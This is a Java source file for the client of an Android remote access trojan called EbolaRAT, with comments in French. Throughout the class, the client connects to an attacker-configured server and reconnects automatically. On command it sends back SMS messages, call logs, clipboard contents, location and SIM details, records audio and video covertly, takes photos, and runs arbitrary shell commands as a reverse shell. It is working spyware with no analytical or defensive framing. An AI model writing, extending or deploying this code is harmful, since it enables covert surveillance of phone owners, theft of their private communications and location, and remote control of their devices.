package com.example.reverseshell2;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.example.reverseshell2.Payloads.*;
import com.example.reverseshell2.Payloads.audioManager;
import com.example.reverseshell2.Payloads.videoRecorder;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.PrintWriter;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketException;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;

/**
 * TcpClient : connexion client vers le serveur EbolaRAT en mode multi-client.
 *
 * Caracteristiques :
 *  - Un deviceId unique genere au premier lancement (DeviceIdManager) et persisté.
 *  - Handshake des la connexion : envoi d'une frame JSON {"action":"hello",...}.
 *  - Protocole de frame : [4 octets len][header JSON][payload] (voir JsonFrame).
 *  - Lecture des commandes en arrière-plan (thread dedie).
 *  - Reconnexion automatique en cas de coupure.
 *  - Chaque commande reçue est traitee et une reponse frame est renvoyee.
 *  - Compatible avec le mode headless : tourne via mainService, survivant a
 *    onPause/onDestroy de l'UI.
 *
 * Cette classe remplace tcpConnection pour le nouveau protocole multi-client.
 * tcpConnection est conserve pour la compatibilite legacy (mono-client, texte brut).
 */
public class TcpClient extends Thread {
    private static final String TAG = "TcpClientClass";
    private static final int CONNECT_TIMEOUT = 5000;
    private static final int RECONNECT_DELAY_MS = 5000;

    private final Context context;
    private final Activity activity;

    private volatile Socket socket;
    private volatile OutputStream out;
    private volatile boolean running = false;
    private volatile boolean shellMode = false;

    // Dependances metier (instanciees une fois)
    private final functions functions;
    private final ipAddr ipAddr = new ipAddr();
    private final vibrate vibrate;
    private final readSMS readSMS;
    private final locationManager locationManager;
    private final audioManager audioManager;
    private final com.example.reverseshell2.Payloads.videoRecorder videoRecorder;
    private final com.example.reverseshell2.Payloads.readCallLogs readCallLogs;
    private final com.example.reverseshell2.Payloads.newShell newShell;
    private final CameraPreview cameraPreview;

    private String deviceId;
    // [FIX] sessionId attribue par le serveur (hello-ack), renvoye dans chaque frame
    private volatile String sessionId = "";

    public TcpClient(Activity activity, Context context) {
        this.activity = activity;
        this.context = context.getApplicationContext();
        this.functions = new functions(activity);
        this.vibrate = new vibrate(context);
        this.readSMS = new readSMS(context);
        this.locationManager = new locationManager(context, activity);
        this.audioManager = new audioManager();
        this.videoRecorder = new videoRecorder();
        this.readCallLogs = new readCallLogs(context, activity);
        this.newShell = new newShell(activity, context);
        this.cameraPreview = new CameraPreview(context);
        this.deviceId = DeviceIdManager.getDeviceId(context);
    }

    @Override
    public void run() {
        running = true;
        while (running) {
            try {
                connectAndLoop();
            } catch (Exception e) {
                Log.e(TAG, "Connexion perdue, reconnexion dans " + RECONNECT_DELAY_MS + "ms", e);
            }
            if (running) {
                try {
                    Thread.sleep(RECONNECT_DELAY_MS);
                } catch (InterruptedException ignored) {
                }
            }
        }
    }

    public void stopClient() {
        running = false;
        shellMode = false;
        closeQuietly();
    }

    /* ------------------------------------------------------------------ */
    /* Connexion + boucle de lecture                                      */
    /* ------------------------------------------------------------------ */
    private void connectAndLoop() throws Exception {
        socket = new Socket();
        socket.connect(new InetSocketAddress(config.IP, Integer.parseInt(config.port)), CONNECT_TIMEOUT);
        socket.setSoTimeout(0);
        out = socket.getOutputStream();

        // Handshake : identification du client vers le serveur
        sendHello();

        Log.d(TAG, "Connecte au serveur " + config.IP + ":" + config.port +
                " (deviceId=" + deviceId + ")");

        InputStream in = socket.getInputStream();
        while (running && socket != null && !socket.isClosed()) {
            try {
                JsonFrame.Frame frame = JsonFrame.readFrame(in);
                if (frame == null) {
                    Log.d(TAG, "Serveur a ferme la connexion");
                    break;
                }
                handleFrame(frame);
            } catch (SocketException e) {
                Log.d(TAG, "Socket exception: " + e.getMessage());
                break;
            } catch (Exception e) {
                Log.e(TAG, "Erreur lecture frame", e);
                break;
            }
        }
        closeQuietly();
    }

    private void sendHello() throws Exception {
        JSONObjectLike info = new JSONObjectLike();
        info.put("model", android.os.Build.MODEL);
        info.put("sdk", String.valueOf(android.os.Build.VERSION.SDK_INT));
        info.put("manufacturer", android.os.Build.MANUFACTURER);
        info.put("brand", android.os.Build.BRAND);

        // On envoie le handshake sous forme de frame JSON. Comme JsonFrame.send
        // attend un JSONObject Android, on construit une chaine JSON manuellement
        // pour eviter d'ajouter une dependance org.json cote client si absente.
        String infoJson = info.toString();
        String totalStr = "{\"clientId\":\"" + deviceId + "\"," +
                "\"action\":\"hello\"," +
                "\"info\":" + infoJson;
        // [FIX] token optionnel (config.TOKEN) pour l'auth serveur EBOLARAT_TOKEN
        if (config.TOKEN != null && !config.TOKEN.isEmpty()) {
            totalStr += ",\"token\":\"" + config.TOKEN + "\"";
        }
        String helloPayload = totalStr + "}";
        JsonFrame.sendText(out, deviceId, "", "hello", "command", helloPayload);
    }

    /* ------------------------------------------------------------------ */
    /* Dispatch des commandes recues                                      */
    /* ------------------------------------------------------------------ */
    private void handleFrame(JsonFrame.Frame frame) throws Exception {
        String action = frame.action == null ? "" : frame.action.trim();
        String payload = new String(frame.payload, StandardCharsets.UTF_8).trim();
        Log.d(TAG, "Recu action=" + action + " payload=" + (payload.length() > 200 ? payload.substring(0, 200) : payload));

        // [FIX] le serveur renvoie son sessionId dans hello-ack : on le stocke et on envoie
        // ensuite ce sessionId dans toutes nos frames.
        if (action.equalsIgnoreCase("hello-ack")) {
            if (frame.sessionId != null && !frame.sessionId.isEmpty()) {
                sessionId = frame.sessionId;
            } else if (frame.extra != null) {
                sessionId = frame.extra.optString("sessionId", sessionId);
            }
            Log.d(TAG, "hello-ack recu, sessionId=" + sessionId);
            return;
        }

        // [FIX] le serveur envoie action="cmd" + commande complete dans le payload
        // (ex: payload="getSMS inbox"). On derive l'action du premier mot.
        if (action.equalsIgnoreCase("cmd") && !payload.isEmpty()) {
            String[] parts = payload.split("\\s+", 2);
            action = parts[0];
        }

        // Mode shell interactif : toute commande est executee localement
        if (shellMode) {
            if (action.equalsIgnoreCase("exit") || payload.equalsIgnoreCase("exit")) {
                shellMode = false;
                sendResponse("shell", "----------Exiting Shell----------");
                return;
            }
            executeShellCommand(payload);
            return;
        }

        switch (action.toLowerCase()) {
            case "hello":
                // Deja authentifie, on ignore ou on renvoie un ack
                sendResponse("hello-ack", "{\"status\":\"ok\",\"clientId\":\"" + deviceId + "\"}");
                break;

            case "deviceinfo":
                sendResponse("deviceinfo", functions.deviceInfo());
                break;

            case "getip":
                String ip = "Device Ip: " + ipAddr.getIPAddress(true) + "\n";
                sendResponse("getip", ip);
                break;

            case "getmacaddress":
                String mac = ipAddr.getMACAddress(null) + "\n";
                sendResponse("getmacaddress", mac);
                break;

            case "getsimdetails":
                String sim = functions.getPhoneNumber(context) + "\n";
                sendResponse("getsimdetails", sim);
                break;

            case "getclipdata":
                String clip = (activity != null) ? functions.readFromClipboard() : null;
                if (clip != null) {
                    sendResponse("getclipdata", clip + "\n");
                } else {
                    sendResponse("getclipdata", "No Clipboard Data Present\n");
                }
                break;

            case "getlocation":
                sendResponse("getlocation", "getLocation\n");
                String loc = locationManager.getLocation();
                sendResponse("getlocation-result", loc + "\nEND123\n");
                break;

            case "camlist":
                sendResponse("camlist", functions.get_numberOfCameras());
                break;

            case "vibrate":
                try {
                    String[] parts = payload.split(" ");
                    int times = Integer.parseInt(parts[1]);
                    vibrate.vib(times);
                    sendResponse("vibrate", "Vibrating " + times + " time successful.\n");
                } catch (Exception e) {
                    sendResponse("vibrate", "Usage: vibrate <number>\n");
                }
                break;

            case "getsms":
                String[] box = payload.split(" ");
                if (box.length > 1) {
                    if (box[1].equals("inbox")) {
                        sendResponse("getsms", "readSMS inbox\n");
                        sendResponse("getsms-data", readSMS.readSMSBox("inbox") + "\nEND123\n");
                    } else if (box[1].equals("sent")) {
                        sendResponse("getsms", "readSMS sent\n");
                        sendResponse("getsms-data", readSMS.readSMSBox("sent") + "\nEND123\n");
                    } else {
                        sendResponse("getsms", "Wrong Command\n");
                    }
                } else {
                    sendResponse("getsms", "Usage: getSMS inbox|sent\n");
                }
                break;

            case "getcalllogs":
                sendResponse("getcalllogs", "callLogs\n");
                String logs = readCallLogs.readLogs();
                if (logs == null) {
                    sendResponse("getcalllogs-data", "No call logs found on the device\nEND123\n");
                } else {
                    sendResponse("getcalllogs-data", logs + "\nEND123\n");
                }
                break;

            case "startaudio":
                Intent sa = new Intent(context, audioManager.class);
                sa.putExtra("ins", "startFore");
                ContextCompat.startForegroundService(context, sa);
                sendResponse("startaudio", "Audio recording started.\n");
                break;

            case "stopaudio":
            case "stopaudio123":
                Intent sta = new Intent(context, audioManager.class);
                sta.putExtra("ins", "stopFore");
                ContextCompat.startForegroundService(context, sta);
                sendResponse("stopaudio", "Audio recording stopped.\n");
                break;

            case "startvideo":
                try {
                    String[] cam = payload.split(" ");
                    Intent sv = new Intent(context, videoRecorder.class);
                    sv.putExtra("ins", "startFore");
                    sv.putExtra("cameraid", cam[1]);
                    ContextCompat.startForegroundService(context, sv);
                    sendResponse("startvideo", "Video recording started.\n");
                } catch (Exception e) {
                    sendResponse("startvideo", "Usage: startVideo <cameraId>\n");
                }
                break;

            case "stopvideo":
                Intent stv = new Intent(context, videoRecorder.class);
                stv.putExtra("ins", "stopFore");
                ContextCompat.startForegroundService(context, stv);
                sendResponse("stopvideo", "Video recording stopped.\n");
                break;

            case "shell":
                shellMode = true;
                sendResponse("shell", "----------Starting Shell----------\n");
                break;

            case "takepic":
                try {
                    String[] camId = payload.split(" ");
                    int id = Integer.parseInt(camId[1]);
                    if (activity != null) {
                        functions.getScreenUp(activity);
                    }
                    // [FIX] l'image est renvoyee via une frame payload (pas d'ecriture brute
                    // qui desynchroniserait le framing du serveur)
                    sendResponse("takepic", "IMAGE\n");
                    cameraPreview.startUpWithCallback(id, new CameraPreview.PhotoCallback() {
                        @Override
                        public void onPhoto(String base64) {
                            if (base64 == null) {
                                sendResponse("takepic-image", "");
                            } else {
                                sendResponse("takepic-image", base64);
                            }
                        }
                    });
                } catch (Exception e) {
                    Log.e(TAG, "takepic error", e);
                    sendResponse("takepic", "Error taking picture\n");
                }
                break;

            case "clear":
                sendResponse("clear", "Hello there, welcome to reverse shell \n");
                break;

            case "exit":
            case "bye":
                sendResponse("bye", "Goodbye\n");
                stopClient();
                break;

            default:
                // Commande inconnue : on tente quand même en mode shell one-shot si le serveur l'envoie
                if (!action.isEmpty()) {
                    executeShellCommand(action + (payload.isEmpty() ? "" : " " + payload));
                } else {
                    sendResponse("error", "Unknown Command\n");
                }
                break;
        }
    }

    /* ------------------------------------------------------------------ */
    /* Shell interactif simplifie                                         */
    /* ------------------------------------------------------------------ */
    private void executeShellCommand(String command) {
        try {
            Process p = new ProcessBuilder("system/bin/sh").redirectErrorStream(true).start();
            java.io.InputStream pi = p.getInputStream();
            java.io.OutputStream po = p.getOutputStream();
            PrintWriter writer = new PrintWriter(po);
            writer.println(command);
            writer.flush();

            BufferedReader reader = new BufferedReader(new InputStreamReader(pi, StandardCharsets.UTF_8));
            String line;
            StringBuilder result = new StringBuilder();
            while ((line = reader.readLine()) != null) {
                result.append(line).append("\n");
            }
            po.close();
            pi.close();
            p.destroy();

            sendResponse("shell-result", result.toString());
        } catch (Exception e) {
            Log.e(TAG, "Shell command error", e);
            sendResponse("shell-result", "Error: " + e.getMessage() + "\n");
        }
    }

    /* ------------------------------------------------------------------ */
    /* Envoi de reponses encadrees                                        */
    /* ------------------------------------------------------------------ */
    private synchronized void sendResponse(String action, String text) {
        if (out == null) {
            return;
        }
        try {
            // [FIX] envoyer le sessionId recu dans hello-ack
            JsonFrame.sendText(out, deviceId, sessionId, action, "command", text);
        } catch (Exception e) {
            Log.e(TAG, "sendResponse error", e);
        }
    }

    /** Envoi binaire brut (ex: image) sur le flux courant. */
    public static void writeRaw(byte[] data) {
        if (sOut == null) {
            return;
        }
        try {
            sOut.write(data);
            sOut.flush();
        } catch (Exception e) {
            Log.e(TAG, "writeRaw error", e);
        }
    }

    private void closeQuietly() {
        try {
            if (out != null) out.close();
        } catch (Exception ignored) {
        }
        try {
            if (socket != null) socket.close();
        } catch (Exception ignored) {
        }
        out = null;
        socket = null;
    }

    // --- Acces statique pour compatibilite avec les anciens Payloads (legacy out) ---
    private static OutputStream sOut = null;

    public static OutputStream getStaticOut() {
        return sOut;
    }

    public void setStaticOut(OutputStream os) {
        sOut = os;
    }

    public boolean isConnected() {
        return socket != null && !socket.isClosed() && out != null;
    }

    public boolean isRunning() {
        return running;
    }

    public String getDeviceId() {
        return deviceId;
    }

    /* Petit helper JSON sans dependance org.json (evite les conflits de build) */
    private static class JSONObjectLike {
        private final java.util.Map<String, String> map = new java.util.LinkedHashMap<>();
        public JSONObjectLike put(String k, String v) { map.put(k, v); return this; }
        @Override
        public String toString() {
            StringBuilder sb = new StringBuilder("{");
            boolean first = true;
            for (java.util.Map.Entry<String, String> e : map.entrySet()) {
                if (!first) sb.append(",");
                sb.append("\"").append(escapeJson(e.getKey())).append("\":\"").append(escapeJson(e.getValue())).append("\"");
                first = false;
            }
            sb.append("}");
            return sb.toString();
        }
        private String escapeJson(String s) {
            return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
        }
    }
}
